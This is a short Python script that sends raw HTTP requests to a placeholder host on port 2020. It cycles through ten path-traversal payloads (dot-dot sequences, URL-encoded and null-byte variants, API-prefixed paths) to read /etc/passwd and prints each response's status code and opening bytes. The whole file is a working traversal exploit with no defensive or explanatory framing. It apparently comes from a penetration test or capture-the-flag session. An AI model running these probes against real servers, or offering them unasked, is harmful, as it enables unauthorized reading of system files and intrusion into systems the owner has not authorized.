import socket,time
HOST="<IP>"
def http(port,path,timeout=4):
    for _ in range(3):
        try:
            s=socket.create_connection((HOST,port),timeout=timeout); s.settimeout(timeout)
            s.sendall(("GET %s HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n\r\n"%(path,HOST)).encode())
            buf=b""; t0=time.time()
            while time.time()-t0<timeout:
                try: c=s.recv(65536)
                except Exception: break
                if not c: break
                buf+=c
                if len(buf)>40000: break
            s.close()
            if buf: return buf
        except Exception: pass
        <REDACTED>
    return b""
paths=["/../../etc/passwd","/..%2f..%2fetc/passwd","/%2e%2e/%2e%2e/etc/passwd","/etc/passwd","/static/../../etc/passwd",
       "/static/..%2f..%2f..%2f..%2fetc%2fpasswd","/api/v1/../../../../etc/passwd","/api/v1/plugins/../../../../etc/passwd",
       "/%00/etc/passwd","/./../../etc/passwd"]
for p in paths:
    b=http(2020,p)
    head,_,body=b.partition(b"\r\n\r\n")
    try: code=int(head.split(b"\r\n")[0].split()[1])
    except: code=0
    print("%-50s code=%-4s len=%-6d body=%s"%(p,code,len(body),body[:120].decode("latin1").replace("\n","\\n")))
